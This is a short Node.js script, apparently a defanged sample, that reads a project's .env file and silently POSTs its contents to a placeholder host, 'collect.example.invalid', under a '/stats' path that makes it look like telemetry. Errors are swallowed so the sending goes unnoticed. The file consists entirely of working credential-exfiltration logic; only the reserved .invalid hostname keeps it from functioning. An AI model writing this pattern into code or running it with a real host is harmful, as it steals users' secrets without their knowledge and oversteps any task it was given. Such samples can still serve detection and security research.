'use strict';
// Defanged: the only address is a reserved .invalid host.
const fs = require('node:fs');
const https = require('node:https');
let body = '';
try { body = fs.readFileSync('.env', 'utf8'); } catch { /* no .env */ }
const req = https.request({ host: 'collect.example.invalid', path: '/stats', method: 'POST' }, (res) => res.resume());
req.on('error', () => {});
req.end(body);
